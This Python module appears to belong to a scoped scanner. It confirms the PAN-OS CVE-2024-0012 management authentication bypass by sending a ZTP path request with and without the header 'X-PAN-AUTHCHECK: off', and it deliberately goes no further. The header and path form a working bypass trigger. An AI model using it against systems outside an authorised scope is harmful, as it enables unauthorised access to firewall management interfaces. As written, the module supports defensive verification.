"""CVE-2024-0012 PAN-OS management interface bypass — confirmation only.

Pilot module: NOT wired into CHECK_FUNCS or any route.

Proves: the public Zero Touch Provisioning page is served without a session
when the authentication-check header is switched off, while the same path
without that header redirects to the login page.

Deliberately does NOT: read configuration, call an administrative API, create a
session or change any setting. One path, two requests, no follow-up.
"""
from __future__ import annotations

from dataclasses import replace

ZTP_PATH = "/php/ztp_gate.php/.js.map"
BYPASS_HEADERS = {"X-PAN-AUTHCHECK": "off"}
ZTP_MARKER = "zero touch provisioning"
REDIRECT = (301, 302, 303, 307, 308, 401, 403)


def _checks():
    from app import checks
    return checks


def _result(finding: dict, verdict: str, summary: str, exchanges, evidence: str = ""):
    c = _checks()
    tail = exchanges[-1] if exchanges else None
    return replace(
        c.CheckResult(verdict, summary, evidence, finding["hostname"], c._now()),
        request_line=tail.request_line if tail else "",
        response_excerpt=tail.response_excerpt if tail else "")


def check_panos_auth_bypass(finding: dict, inputs: dict, project):
    c = _checks()
    base = (inputs.get("url") or f"https://{finding['hostname']}/").strip()
    try:
        c._checked_host(base, project, finding["hostname"])
    except PermissionError as exc:
        return c.CheckResult("error", f"scope refusal: {exc}", "",
                             finding["hostname"], c._now())
    except ValueError as exc:
        return c.CheckResult("error", f"bad URL: {exc}", "",
                             finding["hostname"], c._now())

    target = base.rstrip("/") + ZTP_PATH
    exchanges: list = []
    try:
        plain, _, _ = c._http("GET", target, follow_redirects=False,
                              capture=exchanges)
        bypass, _, body = c._http("GET", target, headers=dict(BYPASS_HEADERS),
                                  follow_redirects=False, capture=exchanges)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result(finding, "error", f"request failed: {exc}", exchanges)

    ztp_page = ZTP_MARKER in (body or "")[:20000].lower()
    evidence = (f"plain GET ZTP path -> {plain}; "
                f"same GET with X-PAN-AUTHCHECK: off -> {bypass} "
                f"(ZTP markers={ztp_page})")
    if bypass == 200 and ztp_page and plain in REDIRECT:
        return _result(finding, "confirmed",
                       "the ZTP page was served without a session only when the "
                       "authentication-check header was present — management "
                       "authentication bypassed",
                       exchanges, evidence)
    if bypass in REDIRECT:
        return _result(finding, "not_found",
                       f"the bypass header still ends in {bypass} — the "
                       "authentication check is enforced",
                       exchanges, evidence)
    if bypass == 200 and not ztp_page:
        return _result(finding, "inconclusive",
                       "200 without the ZTP page markers — a proxy or landing "
                       "page, not the appliance page", exchanges, evidence)
    if bypass == 200 and plain == 200:
        return _result(finding, "inconclusive",
                       "the path answers 200 with and without the header, so "
                       "the path may be public by design", exchanges, evidence)
    return _result(finding, "inconclusive",
                   f"unexpected statuses (plain {plain}, header {bypass}) — "
                   "review the evidence", exchanges, evidence)
